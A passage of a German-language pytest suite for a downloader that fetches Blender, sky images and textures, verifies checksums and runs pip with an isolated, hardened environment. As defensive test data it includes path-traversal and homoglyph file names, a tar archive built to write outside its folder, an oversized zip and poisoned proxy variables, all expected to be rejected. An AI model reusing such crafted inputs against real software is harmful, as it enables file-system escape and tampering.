            self.da = rc == 0
        elif "-c" in argv:
            rc = 0 if self.da else 1
        return subprocess.CompletedProcess(argv, rc, "", "pip: fehler" if rc else "")


def _lauf(server: _Server, tmp_path: Path, **aenderung) -> B.Lauf:
    top = "blender-5.2.2-linux-x64"
    blender = aenderung.pop("blender", _tar(top))
    himmel = {f"h{i}.hdr": f"himmel{i}".encode() for i in range(2)}
    material = {"Concrete037_1K-JPG.zip": _zip("Concrete037_1K-JPG")}
    material.update(aenderung.pop("material", {}))
    server.dateien[f"/{top}.tar.xz"] = blender
    dateien = [B.Datei("blender", f"{top}.tar.xz", server.url(f"/{top}.tar.xz"),
                       aenderung.pop("blender_summe", _sha(blender)), top)]
    for n, d in himmel.items():
        server.dateien[f"/{n}"] = d
        dateien.append(B.Datei("himmel", n, server.url(f"/{n}"), _sha(d), n.split(".")[0]))
    for n, d in material.items():
        server.dateien[f"/{n}"] = d
        dateien.append(B.Datei("material", n, server.url(f"/{n}"), _sha(d), "sichtbeton"))
    return B.Lauf(ordner=tmp_path / "bausteine", dateien=tuple(dateien), hosts=frozenset({"127.0.0.1"}),
                  schemata=("http",), op=B.oeffner(http_erlaubt=True),
                  ausfuehren=aenderung.pop("ausfuehren", _Ausfuehren()), python="/usr/bin/python3")


def _bericht(ausgabe: str) -> dict:
    zeilen = {}
    for z in ausgabe.splitlines():
        teile = z.split(None, 2)
        if z.startswith("  ") and len(teile) >= 2 and teile[0] in B.ORDNUNG:
            zeilen[teile[0]] = teile[1]
    return zeilen


@pytest.fixture(autouse=True)
def _platz(monkeypatch):
    monkeypatch.setattr(B, "MIN_FREI", 0)


def test_holen_holt_jeden_baustein_und_der_zweite_lauf_nichts_neu(server, tmp_path, capsys):
    lauf = _lauf(server, tmp_path)
    assert B.holen(lauf) == 0
    aus = capsys.readouterr().out
    assert _bericht(aus) == {"blender": "geholt", "ifc": "geholt", "himmel": "geholt", "material": "geholt",
                             "rhino": "geholt", "umfeld": "verlangt", "sprache": "verlangt"}, aus
    o = tmp_path / "bausteine"
    assert os.access(o / "blender" / "blender-5.2.2-linux-x64" / "blender", os.X_OK)
    assert (o / "material" / "sichtbeton__Concrete037_1K-JPG_Color.jpg").is_file()
    umgebung = (o / "umgebung.sh").read_text(encoding="utf-8")
    assert "AIIMAGING_BLENDER=" in umgebung and "AIIMAGING_UMFELD_ORDNER=" in umgebung
    assert not [p for p in o.rglob("*") if p.name.endswith(".teil") or ".entpackt-" in p.name]
    anzahl = len(server.log)
    assert B.holen(lauf) == 0
    assert _bericht(capsys.readouterr().out)["himmel"] == "vorhanden" and len(server.log) == anzahl


def test_pip_laeuft_ohne_konfiguration_proxy_und_mit_festem_index(server, tmp_path, monkeypatch):
    for n, w in (("https_proxy", "http://127.0.0.1:9"), ("PIP_INDEX_URL", "http://127.0.0.1:9/simple"),
                 ("PIP_CONFIG_FILE", "/tmp/x"), ("PYTHONPATH", "/tmp"), ("OLLAMA_HOST", "127.0.0.1:9")):
        monkeypatch.setenv(n, w)
    aus = _Ausfuehren()
    B.holen(_lauf(server, tmp_path, ausfuehren=aus))
    pip = [a for a, _ in aus.aufrufe if "install" in a]
    assert len(pip) == 2
    for teil in ("-I", "--isolated", "--require-hashes", "--only-binary=:all:", "--no-input"):
        assert teil in pip[0], teil
    assert pip[0][pip[0].index("--index-url") + 1] == "https://pypi.org/simple"
    for a, env in aus.aufrufe:
        if "pip" in a:   # A1234/A1239: jeder pip-Aufruf trägt genau PIP_CONFIG_FILE und NETRC dazu (beide os.devnull)
            assert set(env) == {"PATH", "HOME", "LANG", "PIP_CONFIG_FILE", "NETRC"}, env
            assert env["PIP_CONFIG_FILE"] == os.devnull and env["NETRC"] == os.devnull, env
        else:
            assert set(env) == {"PATH", "HOME", "LANG"}, env


def test_eine_falsche_pruefsumme_bricht_nur_diesen_baustein_ab(server, tmp_path, capsys):
    assert B.holen(_lauf(server, tmp_path, blender_summe="0" * 64)) == 3
    bericht = _bericht(capsys.readouterr().out)
    assert bericht["blender"] == "abgebrochen" and bericht["himmel"] == "geholt"
    assert not list((tmp_path / "bausteine" / "blender").rglob("*.tar.xz*"))


@pytest.mark.parametrize("art", ["ohne-binary", "ausbruch"])
def test_ein_kaputtes_blender_archiv_ist_nicht_geholt(server, tmp_path, capsys, art):
    tar = _tar("blender-5.2.2-linux-x64", mit_binary=art != "ohne-binary", boese=art == "ausbruch")
    assert B.holen(_lauf(server, tmp_path, blender=tar)) == 3
    assert _bericht(capsys.readouterr().out)["blender"] == "abgebrochen"
    assert not (tmp_path / "ausbruch.txt").exists() and not (tmp_path / "bausteine" / "ausbruch.txt").exists()


@pytest.mark.parametrize("art", ["ohne-farbe", "zu-gross"])
def test_ein_kaputtes_zip_ist_keine_textur(server, tmp_path, capsys, art):
    z = _zip("Concrete037_1K-JPG", farbe=art != "ohne-farbe", gross=art == "zu-gross")
    assert B.holen(_lauf(server, tmp_path, material={"Concrete037_1K-JPG.zip": z})) == 3
    assert _bericht(capsys.readouterr().out)["material"] == "abgebrochen"
    assert not list((tmp_path / "bausteine" / "material").glob("*NormalGL*"))


def test_ein_pip_fehler_bricht_nur_die_ifc_umgebung_ab(server, tmp_path, capsys):
    assert B.holen(_lauf(server, tmp_path, ausfuehren=_Ausfuehren(pip_rc=1))) == 3
    bericht = _bericht(capsys.readouterr().out)
    assert bericht["ifc"] == "abgebrochen" and bericht["blender"] == "geholt"


@pytest.mark.parametrize("name", ["../x", "a/b", "..", ".versteckt", "d\u043ewn", ""])
def test_ein_dateiname_mit_pfad_oder_doppelgaenger_wird_abgewiesen(server, tmp_path, name):
    lauf = _lauf(server, tmp_path)
    lauf.dateien = lauf.dateien + (B.Datei("himmel", name, server.url("/h0.hdr"), "0" * 64, "x"),)
    with pytest.raises(B.Abgewiesen):
        B.holen(lauf)
    assert server.log == []


def test_wenig_platz_wird_vor_dem_abruf_gemeldet(server, tmp_path, monkeypatch):
    monkeypatch.setattr(B, "MIN_FREI", 1 << 62)
    with pytest.raises(B.Abgewiesen, match="2 GB"):
        B.holen(_lauf(server, tmp_path))
    assert server.log == []
